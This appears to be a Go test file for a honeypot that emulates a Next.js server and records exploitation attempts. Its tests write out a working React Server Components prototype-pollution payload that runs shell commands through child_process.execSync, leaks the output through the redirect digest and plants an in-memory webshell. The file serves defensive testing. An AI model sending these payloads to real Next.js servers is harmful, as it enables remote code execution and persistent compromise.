package main

import (
	"strings"
	"testing"
)

// nextPost: POST mit Next-Action und multipart-Körper; parts sind die Inhalte der Teile.
func nextPost(parts ...string) string {
	const b = "----WebKitFormBoundaryTest"
	var body strings.Builder
	for i, p := range parts {
		body.WriteString("--" + b + "\r\nContent-Disposition: form-data; name=\"" + itoa(i) + "\"\r\n\r\n" + p + "\r\n")
	}
	body.WriteString("--" + b + "--\r\n")
	return lurePost("/", "multipart/form-data; boundary="+b, body.String(), "Next-Action: x\r\n")
}

// nextExploit: Teil 0 eines Angriffs; der Code steht in _prefix.
func nextExploit(code string) string {
	return `{"then":"$1:__proto__:then","status":"resolved_model","_response":{"_prefix":` + jstr(code) + `}}`
}

func TestNextPages(t *testing.T) {
	m := lureTest(t, "nextjs")
	resp, body, evs := lureDo(t, m, lureGet("/"))
	if resp.StatusCode != 200 || resp.Header.Get("X-Powered-By") != "Next.js" || !strings.Contains(strings.ToLower(resp.Header.Get("Vary")), "rsc, next-router-state-tree") || !strings.Contains(body, "/_next/static/") {
		t.Fatalf("Startseite: %d %v", resp.StatusCode, resp.Header)
	}
	if r := findEv(evs, "request"); len(r) != 1 || dataStr(r[0], "lure") != "nextjs" {
		t.Errorf("Ereignis: %v", evs)
	}
	i := strings.Index(body, "/_next/static/chunks/main-app-") // jede verlinkte Datei muss es geben
	js := body[i : i+strings.Index(body[i:], `"`)]
	if resp, body, _ := lureDo(t, m, lureGet(js)); resp.StatusCode != 200 || !strings.Contains(body, nextVersion) {
		t.Errorf("%s: %d", js, resp.StatusCode)
	}
	if resp, body, _ := lureDo(t, m, lureGet("/", "RSC: 1\r\n")); resp.Header.Get("Content-Type") != "text/x-component" || !strings.HasPrefix(body, "1:") {
		t.Errorf("RSC: %v", resp.Header)
	}
	if resp, body, _ := lureDo(t, m, lureGet("/x/<script>")); resp.StatusCode != 404 || !strings.Contains(body, "This page could not be found.") || strings.Contains(body, "/x/") {
		t.Errorf("404: %d", resp.StatusCode)
	}
	if _, body, _ := lureDo(t, m, lureGet("/.env")); !strings.Contains(body, "DB_PASSWORD") {
		t.Error("Köderdatei /.env verdeckt")
	}
}

func TestNextReact2Shell(t *testing.T) {
	m := lureTest(t, "")
	// harmlose Probe der Scanner: 500 mit digest, kein Befehl
	resp, body, evs := lureDo(t, m, nextPost("{}", `["$1:aa:aa"]`))
	if resp.StatusCode != 500 || !strings.Contains(body, `E{"digest"`) || len(findEv(evs, "command")) != 0 {
		t.Fatalf("Probe: %d %q", resp.StatusCode, body)
	}
	// gewöhnlicher Aufruf einer Aktion: unbekannt, nicht verwundbar
	if resp, _, _ := lureDo(t, m, nextPost(`["hallo"]`)); resp.StatusCode != 404 || resp.Header.Get("X-Nextjs-Action-Not-Found") != "1" {
		t.Errorf("normale Aktion: %d", resp.StatusCode)
	}
	code := "var res=process.mainModule.require('child_process').execSync('CMD').toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});"
	resp, _, evs = lureDo(t, m, nextPost(nextExploit(strings.Replace(code, "CMD", "echo $((41*271))", 1)), `"$@0"`))
	if got := resp.Header.Get("X-Action-Redirect"); resp.StatusCode != 303 || got != "/login?a=11111;push" {
		t.Errorf("Rechenprobe: %d %q", resp.StatusCode, got)
	}
	c := findEv(evs, "command")
	if len(c) != 1 || dataStr(c[0], "input") != "echo $((41*271))" || dataStr(c[0], "cve") != nextCVE || dataStr(c[0], "lure") != "nextjs" {
		t.Errorf("Befehl: %v", c)
	}
	resp, _, _ = lureDo(t, m, nextPost(nextExploit(strings.Replace(code, "CMD", "id", 1)), `"$@0"`))
	if got := resp.Header.Get("X-Action-Redirect"); got != "/login?a=uid=0%28root%29%20gid=0%28root%29%20groups=0%28root%29;push" {
		t.Errorf("id: %q", got)
	}
	// Windows-Variante scheitert auf einem Linux-Server
	if resp, _, _ = lureDo(t, m, nextPost(nextExploit(strings.Replace(code, "CMD", `powershell -c "41*271"`, 1)), `"$@0"`)); resp.StatusCode != 500 {
		t.Errorf("powershell: %d", resp.StatusCode)
	}
	// fremdes Umleitungsziel und Zeilenumbrüche kommen nicht in die Kopfzeile
	for _, loc := range []string{"//evil.example/", "https://evil.example/"} {
		resp, _, _ = lureDo(t, m, nextPost(nextExploit("throw {digest:`NEXT_REDIRECT;push;"+loc+";307;`}")))
		if resp.Header.Get("X-Action-Redirect") != "" {
			t.Errorf("Umleitung auf %s", loc)
		}
	}
	// Ausgabe im Feld digest
	_, body, _ = lureDo(t, m, nextPost(nextExploit("var r=process.mainModule.require('child_process').execSync('whoami').toString();throw Object.assign(new Error('x'),{digest:r})")))
	if !strings.Contains(body, `E{"digest":"root"}`) {
		t.Errorf("digest: %q", body)
	}
	// Webshell im Speicher: derselbe Absender sieht sie danach
	lureDo(t, m, nextPost(nextExploit(`if(url.pathname === '/exec-x7'){res.end(require('child_process').execSync(q.cmd))}`)))
	if _, body, evs = lureDo(t, m, lureGet("/exec-x7?cmd=whoami")); body != "root\n" || len(findEv(evs, "command")) != 1 {
		t.Errorf("Webshell: %q", body)
	}
}

func TestNextWithoutLure(t *testing.T) {
	m := lureTest(t, "off")
	if resp, _, _ := lureDo(t, m, nextPost(`["$1:aa:aa"]`)); resp.Header.Get("X-Powered-By") != "" {
		t.Error("Köder antwortet, obwohl aus")
	}
}

// Eine Ausgabe, die mit "/" beginnt, darf aus "/${x}" keine fremde Adresse machen (Fund des Fuzzings).
func TestNextRedirectStaysLocal(t *testing.T) {
	for _, out := range []string{"/evil.example/x", "//evil.example"} {
		loc, _, ok := nextRedirect("NEXT_REDIRECT;push;/${x};307;", out)
		if !ok || strings.HasPrefix(loc, "//") || !strings.HasPrefix(loc, "/%2F") {
			t.Errorf("%q: %q %v", out, loc, ok)
		}
	}
}

func FuzzNextPayload(f *testing.F) {
	f.Add("multipart/form-data; boundary=x", []byte("--x\r\nA: b\r\n\r\n[\"$1:aa:aa\"]\r\n--x--"))
	f.Add("multipart/form-data; boundary=x", []byte("--x\r\n\r\n"+nextExploit("throw `NEXT_REDIRECT;push;/a${x};`;pathname === '/x'")+"\r\n--x--"))
	f.Add("", []byte("$1:__proto__:then"))
	f.Add("", []byte("/NEXT_REDIRECT;;/${};0"))
	f.Fuzz(func(t *testing.T, ct string, b []byte) {
		if len(b) > maxHTTPBody {
			return
		}
		_, code := nextPayload(ct, b)
		for _, c := range []string{code, string(b)} {
			if loc, _, ok := nextRedirect(c, c); ok && (hasCtl(loc) || strings.HasPrefix(loc, "//") || loc[0] != '/' || strings.ContainsAny(loc, " <>\"'")) {
				t.Fatalf("Kopfzeile %q", loc)
			}
			nextShellPath(c)
			nextDigest(c)
		}
	})
}
